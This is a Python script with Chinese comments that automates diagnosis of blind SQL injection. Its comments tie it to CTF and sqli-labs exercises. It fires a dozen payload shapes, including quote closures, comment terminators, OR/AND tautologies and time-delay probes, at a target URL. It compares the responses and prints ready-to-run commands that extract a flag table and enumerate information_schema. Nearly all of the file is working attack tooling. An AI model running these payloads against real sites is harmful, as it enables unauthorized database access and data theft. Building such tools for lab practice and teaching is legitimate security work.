#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
diag.py —— 傻瓜式自动诊断：先搞清"这题到底能不能盲注、该用哪种 payload"

为什么需要它：
    布尔盲注脚本本质上只会干一件事 —— 问数据库"这个条件成立吗"，
    靠"成立 / 不成立时页面长得不一样"来判断答案。
    如果这两种页面对你这条 payload 来说是一样的，脚本就瞎了，
    于是所有答案都变成默认值，最后抽出一堆 \\x7f（等于什么都没抽到）。

    所以：永远先跑诊断，再跑抽取。诊断只发十几个请求，很便宜。

用法（最常用）：
    python diag.py --url "http://T/?username=111*&password=111"
    python diag.py --url "http://T/Less-8/?id=*" --base 1

它会挨个试常见的 payload 结构，把"恒真 / 恒假"两次响应逐项对比，
最后直接告诉你哪种能用、该复制哪条命令、以及为什么其他的不行。
"""
import argparse
import re
import sys
import time

sys.path.insert(0, __import__("os").path.dirname(__import__("os").path.abspath(__file__)))

try:
    import bool_blind as bb
except ImportError:
    sys.exit("[!] 找不到 bool_blind.py，请把两个文件放同一目录")


def log(msg=""):
    sys.stdout.write(str(msg) + "\n")
    sys.stdout.flush()


# --------------------------------------------------------------------------- #
# 候选结构：(名字, 恒真模板, 恒假模板, 说明)
# 模板里的 {q} 就是"要问的问题"，{b} 是原值（用户名 / id 等）
# --------------------------------------------------------------------------- #
def candidates(base):
    """返回 (名字, 恒真模板, 恒假模板, 说明)。

    ⚠️ 两条模板都填同一个条件（默认 "1=1"），真假由模板自己的 NOT 决定。
       为什么不能用 "111' or (1=1)#" 配 "111' or (1=2)#" 来判断？
       因为如果 111 这个用户在库里真实存在，`username='111' or ...` 的左边就是真，
       "or (1=2)" 也照样为真 —— 两边都真，你会误以为"没有差异、不能注入"。
       正确做法：恒假那支必须是 `or not (1=1)`。
    """
    b = base if base else "1"
    return [
        ("万能形状 AND+假",
         "%s' and ({q}) or (1=2)#" % b,
         "%s' and not ({q}) or (1=2)#" % b,
         "★登录框首选：条件直接决定有没有行，不依赖原值是否存在"),
        ("万能形状 or",
         "%s' or ({q}) and (1=1)#" % b,
         "%s' or not ({q}) and (1=1)#" % b,
         "★另一种万能形状，和上面等价，换着试"),
        ("单引号 + -- -",
         "%s' AND ({q})-- -" % b, "%s' AND NOT ({q})-- -" % b,
         "最常见：单引号闭合 + -- - 注释"),
        ("单引号 + #",
         "%s' AND ({q})#" % b, "%s' AND NOT ({q})#" % b,
         "单引号闭合 + # 注释（MySQL）"),
        ("双引号 + -- -",
         '%s" AND ({q})-- -' % b, '%s" AND NOT ({q})-- -' % b,
         "双引号闭合"),
        ("单引号+括号",
         "%s') AND ({q})-- -" % b, "%s') AND NOT ({q})-- -" % b,
         "原查询带一层括号"),
        ("单引号+双括号",
         "%s')) AND ({q})-- -" % b, "%s')) AND NOT ({q})-- -" % b,
         "原查询带两层括号"),
        ("数字型 AND",
         "%s AND ({q})" % b, "%s AND NOT ({q})" % b,
         "数字型注入（?id=1 这种）"),
        ("单引号 or + #",
         "%s' or ({q})#" % b, "%s' or not ({q})#" % b,
         "登录框常用（但原值真实存在时两支都会命中，慎用）"),
        ("or + #（无引号）",
         "%s or ({q})#" % b, "%s or not ({q})#" % b,
         "数字型 + or"),
        ("双引号 or + #",
         '%s" or ({q})#' % b, '%s" or not ({q})#' % b,
         "双引号 + or"),
        ("or 不用注释",
         "%s or ({q}) or '1'='1" % b, "%s or not ({q}) or '1'='1" % b,
         "注释被过滤时用：手动补齐尾部"),
    ]


def time_probe_pair(runnable=None):
    """取"时间盲注"那对延时探针。

    ⚠️ 直接问 bool_blind 要，绝不在这里手写 —— 手写过一次，结果和脚本实际
    用的格式不一致（诊断说能用、抽取却自检失败）。这里取默认形状；
    真正跑的时候 bool_blind 还会自动试多种延时写法，挑一种真的睡的。
    """
    preset = getattr(runnable, "preset", "gt-id") or "gt-id"
    t_tpl, f_tpl = bb.PRESETS[preset]
    probe_args = argparse.Namespace(
        true_payload=getattr(runnable, "true_payload", None) or t_tpl,
        false_payload=getattr(runnable, "false_payload", None) or f_tpl,
        time_probe=getattr(runnable, "time_probe", None),
        sleep_seconds=getattr(runnable, "sleep_seconds", None),
        time_threshold=getattr(runnable, "time_threshold", None) or 1.0,
    )
    return bb.make_time_probes(probe_args)


def render(tpl, cond):
    return tpl.replace("{q}", cond)


# --------------------------------------------------------------------------- #
# 响应对比
# --------------------------------------------------------------------------- #
def fetch_raw(engine, payload):
    """发一次原始请求（不判定真假，只看原始响应）。"""
    url, data, headers, cookies = engine.build_request(payload)
    t0 = time.time()
    status, text = engine._once(url, data, headers, cookies)
    with engine.lock:          # 手动计数：这里绕过了 engine.fetch
        engine.count += 1
    return {"status": status, "text": text, "len": len(text),
            "ms": (time.time() - t0) * 1000, "url": url, "payload": payload}


def summarise(t, f):
    """对比两次响应；返回 (差异类型 或 None, 人能看懂的描述)。

    差异类型可能是：HTTP 状态码 / 长度 / 内容 / 时间（时间盲注）。
    有请求失败时明确说出来 —— 别把"超时"显示成"两次响应完全一样"。
    """
    if t["status"] == "ERR" or f["status"] == "ERR":
        bad = t if t["status"] == "ERR" else f
        return "错误", ("请求失败：%s\n"
                        "        （超时/被断开时请加大 --timeout，或先确认目标在线）"
                        % str(bad["text"])[:90])
    if t["status"] != f["status"]:
        return "HTTP 状态码", "状态码 %d vs %d" % (t["status"], f["status"])
    if t["len"] != f["len"]:
        return "长度", "长度 %d vs %d 字节（差 %d）" % (
            t["len"], f["len"], abs(t["len"] - f["len"]))
    if t["text"] != f["text"]:
        i, n = 0, min(len(t["text"]), len(f["text"]))
        while i < n and t["text"][i] == f["text"][i]:
            i += 1
        a = t["text"][max(0, i - 12):i + 22].replace("\n", " ").replace("\r", "")
        c = f["text"][max(0, i - 12):i + 22].replace("\n", " ").replace("\r", "")
        return "内容", "长度一样但内容不同\n%-26s 恒真: ...%s...\n%-26s 恒假: ...%s..." % ("", a, "", c)
    gap = (t["ms"] - f["ms"]) / 1000.0
    if gap >= 1.0:
        return "时间", ("页面完全一样，但耗时差 %.2fs（恒真 %.2fs / 恒假 %.2fs）"
                        % (gap, t["ms"] / 1000.0, f["ms"] / 1000.0))
    return None, "两次响应完全一样"


def indicator_words(t, f):
    """找恒真响应里独有、恒假响应里没有的词，用于 --match。"""
    words = re.findall(r"[\u4e00-\u9fa5]{2,12}|[A-Za-z_][A-Za-z0-9_]{3,20}", t["text"])
    out = []
    for w in dict.fromkeys(words):
        if w in f["text"]:
            continue
        if w.lower() in ("html", "body", "head", "div", "span", "http", "https",
                         "charset", "utf", "script", "style", "meta", "title"):
            continue
        out.append(w)
    return out[:3]


# --------------------------------------------------------------------------- #
def parse_args(argv=None):
    p = argparse.ArgumentParser(
        description="布尔盲注自动诊断：告诉你该用哪种 payload（只发十几个请求）",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='示例: python diag.py --url "http://T/?username=111*&password=111"')
    p.add_argument("--url", required=True, help="目标 URL，用 * 标注入点")
    p.add_argument("--base", default="1",
                   help="payload 前面的原值（登录框写你输入的用户名，如 111）")
    p.add_argument("--method", default="GET", type=str.upper, choices=["GET", "POST"])
    p.add_argument("--param", default="id", help="按参数注入时的参数名")
    p.add_argument("--inject", default="replace",
                   choices=["replace", "append", "cookie", "header"])
    p.add_argument("--post-data", default="")
    p.add_argument("--timeout", type=float, default=10.0)
    p.add_argument("--retries", type=int, default=2)
    p.add_argument("--proxy", default=None)
    p.add_argument("--ignore-env-proxy", action="store_true")
    p.add_argument("--no-redirect", action="store_true")
    p.add_argument("-H", "--header", action="append", default=[])
    p.add_argument("-b", "--cookie", action="append", default=[])
    return p


def main(argv=None):
    a = parse_args(argv).parse_args(argv)
    bb.setup_console()

    bb_argv = ["--url", a.url, "--method", a.method, "--param", a.param,
               "--inject", a.inject, "--preset", "plain",
               "--timeout", str(a.timeout), "--retries", str(a.retries),
               # 这里只是借用 bool_blind 的参数体系，expr 必须有 {i} 和 {c} 才通过校验，
               # 诊断过程只用请求引擎，不会真的用它抽取。
               "--expr", "ascii(substr(database(),{i},1))>{c}", "--quiet"]
    if a.post_data:
        bb_argv += ["--post-data", a.post_data]
    if a.proxy:
        bb_argv += ["--proxy", a.proxy]
    if a.ignore_env_proxy:
        bb_argv.append("--ignore-env-proxy")
    if a.no_redirect:
        bb_argv.append("--no-redirect")
    for h in a.header:
        bb_argv += ["-H", h]
    for c in a.cookie:
        bb_argv += ["-b", c]
    args = bb.parse_args(bb_argv)
    engine = bb.RequestEngine(args)

    log("=" * 70)
    log(" 布尔盲注自动诊断")
    log("=" * 70)
    log("目标 : %s %s" % (a.method, a.url))
    log("原值 : %s（payload 前面那部分）" % a.base)
    log("")
    log("脚本只会问数据库一句：这个条件成立吗？")
    log("它靠'成立 / 不成立时页面不一样'来判断答案。")
    log("下面每个结构都发两次请求（恒真 / 恒假），看响应有没有区别。")
    log("")

    try:
        r0 = fetch_raw(engine, a.base)
    except Exception as e:  # noqa: BLE001
        log("[x] 连不上目标：%s" % e)
        log("    检查 URL 是否正确、目标是否在线、是否需要代理。")
        return 1
    log("[0] 基线（原样发 %r）: HTTP %d, %d 字节, %.0f 毫秒"
        % (a.base, r0["status"], r0["len"], r0["ms"]))
    if r0["len"] == 0:
        log("    [!] 响应是空的，先确认这个 URL 在浏览器里能正常打开。")
    log("")

    log("-" * 70)
    log("%-18s %-8s %s" % ("结构", "能用吗", "恒真 vs 恒假的差异"))
    log("-" * 70)

    results = []
    cands = candidates(a.base)
    # 时间盲注探针：不在上面那张表里逐个试格式，而是让 bool_blind 自动挑
    # "真的会睡"的那种写法（裸 IF 在 sqli-labs 这类题上根本不睡）。
    # ⚠️ 这里内部用的是 plain 预设（模板就是 {q}）。直接拿它生成时间 payload 会丢掉
    #    `1' AND (...)-- -` 外壳，永远不睡 —— 所以要给个 preset_hint。
    #    字符串型参数（多数题，含 sqli-labs）默认用 gt-id；纯数字型 URL 才用 int。
    args.preset_hint = "gt-id"
    probe_t, probe_f, shape = bb.pick_time_probe(engine, args,
                                                 verbose=not getattr(a, "quiet", False))
    if probe_t:
        cands.append(("★时间盲注探针", probe_t, probe_f,
                      "页面完全一样时看耗时：恒真明显变慢（%s）" % shape))
        timed_shape = shape
    else:
        cands.append(("★时间盲注探针",) + time_probe_pair(args)
                     + ("页面完全一样时看耗时（本目标未挑到可用的延时写法）",))
        timed_shape = ""
    for name, t_tpl, f_tpl, why in cands:
        try:
            # 两边都填 1=1：真 / 假 由模板里的 NOT 决定（见 candidates 的注释）
            rt = fetch_raw(engine, render(t_tpl, "1=1"))
            rf = fetch_raw(engine, render(f_tpl, "1=1"))
        except Exception as e:  # noqa: BLE001
            log("%-18s %-8s 请求失败：%s" % (name, "错误", e))
            results.append((name, None, None, None, why, t_tpl, f_tpl))
            continue
        kind, detail = summarise(rt, rf)
        if kind == "错误":
            # 请求本身没成功，不能算"这个结构能用"
            log("%-18s %-8s %s" % (name, "有错", detail))
            kind = None
        else:
            log("%-18s %-8s %s" % (name, "可以 ✓" if kind else "不行 ✗", detail))
        results.append((name, kind, rt, rf, why, t_tpl, f_tpl))
    log("-" * 70)
    log("")

    good = [r for r in results if r[1]]
    if not good:
        log("[结论] 以上结构都区分不出'恒真'和'恒假' —— 现在抽数据必然全是乱码。")
        log("")
        log("按顺序排查这 3 个原因：")
        log("  1) 注入点标错了。* 必须放在你确认可控的那个参数上。")
        log("     验证方法：浏览器里 ?username=111' or 1=1#&password=111 能登录成功，")
        log("     就把 * 放在 username 的值上；能成功但换成 1=2 也成功，说明信号没用。")
        log("  2) 后端不是'查到行就算登录成功'（例如先查用户、再单独比密码），")
        log("     那么 WHERE 里的条件根本不决定页面。")
        log("     验证方法：浏览器里把 1=1 改成 1=2，看页面文字/长度是否变化。")
        log("  3) 原值写错了。登录框要写 --base 111（你输的用户名），不是默认的 1。")
        log("")
        log("还不行的话，按顺序做这四件事：")
        log("")
        log("  1) 用对比工具看真实差异 —— 它会把两次响应原文并排打出来：")
        log("     python showdiff.py --url \"%s\" --base %s" % (a.url, a.base))
        log("")
        log("  2) 核对 --base：必须是你在那个输入框里原本填的值。")
        log("     当前是 %r，写错的话所有条件都会失效。" % a.base)
        log("")
        log("  3) 核对 * 的位置：只放在你能控制的参数上，payload 整体替换它。")
        log("     推荐 ?username=*&password=xxx（把原来的值删掉，payload 自带原值）")
        log("     URL 里的 # 记得写成 %23（本工具已自动处理）")
        log("")
        log("  4) 如果页面永远一模一样、连延时探针都没反应：")
        log("     这题可能不是盲注（例如 UNION 注入直接回显数据），")
        log("     或者 SLEEP 被过滤了，换 --time-probe 试别的延时函数。")
        log("     手册：SQLi_Guide.md 第 2 章（排查）、第 3.5 章（时间盲注）")
        log("")
        log("请求统计：共 %d 个请求" % engine.count)
        return 2

    log("[结论] 这些结构能用（恒真和恒假的响应确实不同）：")
    for name, kind, rt, rf, why, t_tpl, f_tpl in good:
        log("  ✓ %-18s 区别在：%s   （%s）" % (name, kind, why))
    log("")

    # ---- 额外提醒：登录框里 or 结构的经典陷阱 ----
    for name, kind, rt, rf, why, t_tpl, f_tpl in good:
        if " or " not in t_tpl.lower():
            continue
        # 「AND + 不存在的原值」如果为假，说明原值是查询条件的一部分，
        # 那么 or 结构里只要原值真实存在，恒真恒假都会返回同一行，信号是假的。
        and_false = render("%s' AND NOT (1=1)#" % a.base, "1=1")
        try:
            r = fetch_raw(engine, and_false)
        except Exception:  # noqa: BLE001
            break
        if not (r["len"] == rf["len"] and r["text"] == rf["text"]):
            break        # 不为假 -> 不是我们要提醒的情形
        log("-" * 70)
        log("[!] 重点提醒（登录框最常见的坑）")
        log("    %s' AND (1=1)# 和 %s' AND (1=2)# 两支都失败，说明" % (a.base, a.base))
        log("    原值 %r 只是查询里的一个普通条件，不是'先校验用户再比对密码'的写法。" % a.base)
        log("    所以在 or 结构里：只要 %r 这一行真实存在，" % a.base)
        log("    or (1=1) 和 or not (1=1) 都会命中同一行 —— 页面看起来一样，")
        log("    你会误以为'这题不能注入'，其实是**恒假那支写错了**。")
        log("")
        log("    正确用法（二选一）：")
        log("      A) or + 一个不存在的原值：  xxx' or ({q})#")
        log("      B) or + 明确的假条件：      %s' or ({q})#   配   %s' or (1=2)#"
            % (a.base, a.base))
        log("      C) 用上面推荐的【万能形状】：%s' and ({q}) or (1=2)#" % a.base)
        log("")
        break

    name, kind, rt, rf, why, t_tpl, f_tpl = good[0]
    probe_t = render(t_tpl, "1=1")
    probe_f = render(f_tpl, "1=1")

    log("=" * 70)
    log("  直接复制下面这条（用的是最好的结构：%s）" % name)
    log("=" * 70)
    log("")
    log("第一步 · 自检（只发 6 个请求，确认判定没搞反）")
    log("python bool_blind.py ^")
    log('  --url "%s" ^' % a.url)
    log('  --true-payload  "%s" ^' % t_tpl)
    log('  --false-payload "%s" ^' % f_tpl)
    log('  --probe-true    "%s" ^' % probe_t)
    log('  --probe-false   "%s" ^' % probe_f)
    if kind == "时间":
        log("  --time-blind ^")
    log("  --expr \"ascii(substr(database(),{i},1))>{c}\" --probe")
    log("")
    log("第二步 · 正式抽 flag（把上面最后的 --probe 换成 --threads 2 --delay 0.1）")
    log("python bool_blind.py ^")
    log('  --url "%s" ^' % a.url)
    log('  --true-payload  "%s" ^' % t_tpl)
    log('  --false-payload "%s" ^' % f_tpl)
    log('  --probe-true    "%s" ^' % probe_t)
    log('  --probe-false   "%s" ^' % probe_f)
    if kind == "时间":
        log("  --time-blind ^")
    log('  --expr "ascii(substr((select group_concat(flag) from flag),{i},1))>{c}" ^')
    log("  --threads 2 --delay 0.1")
    log("")
    if kind == "时间":
        log("说明：这是【时间盲注】—— 页面完全一样，只有耗时不同。")
        log("      脚本已支持，会自动按耗时判定；上面的 --time-blind 只是显式指定。")
        log("      时间盲注天然慢（每问一次要等一次 sleep），用 --delay 0 会更快。")
        log("")
    if kind == "内容":
        words = indicator_words(rt, rf)
        if words:
            log("建议：这题靠内容区分真假，加一个 --match 会更稳（可选）：")
            log('  --match "%s"' % words[0])
            log("")
    elif kind == "长度":
        log("说明：这题靠长度区分真假，脚本会自动识别，不需要额外参数。")
        log("")
    log("抽不到 flag 时（表名/列名不是 flag）：")
    log("  把第二步的 --expr 换成下面两条，先看清结构再取数据：")
    log('  --expr "ascii(substr((select group_concat(table_name) from '
        'information_schema.tables where table_schema=database()),{i},1))>{c}"')
    log("  （或用现成的：加 --list-tables 参数）")
    log("")
    log("请求统计：共 %d 个请求" % engine.count)
    log("=" * 70)

    # 把结论写进文件，2_extract.bat 会直接复用，用户不用手抄参数
    try:
        import json
        import os
        meta = {
            "url": a.url,
            "base": a.base,
            "shape": name,
            "kind": kind,
            "true_payload": t_tpl,
            "false_payload": f_tpl,
            "probe_true": probe_t,
            "probe_false": probe_f,
        }
        path = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                            "last_result.json")
        with open(path, "w", encoding="utf-8") as f:
            json.dump(meta, f, ensure_ascii=False, indent=2)
        log("已把这次可用的结构写进 last_result.json，2_extract.bat 会自动读取，")
        log("不用手抄参数。")
        log("=" * 70)
    except Exception as e:  # noqa: BLE001
        log("[i] 写 last_result.json 失败（不影响使用）：%s" % e)
    return 0


if __name__ == "__main__":
    sys.exit(main())
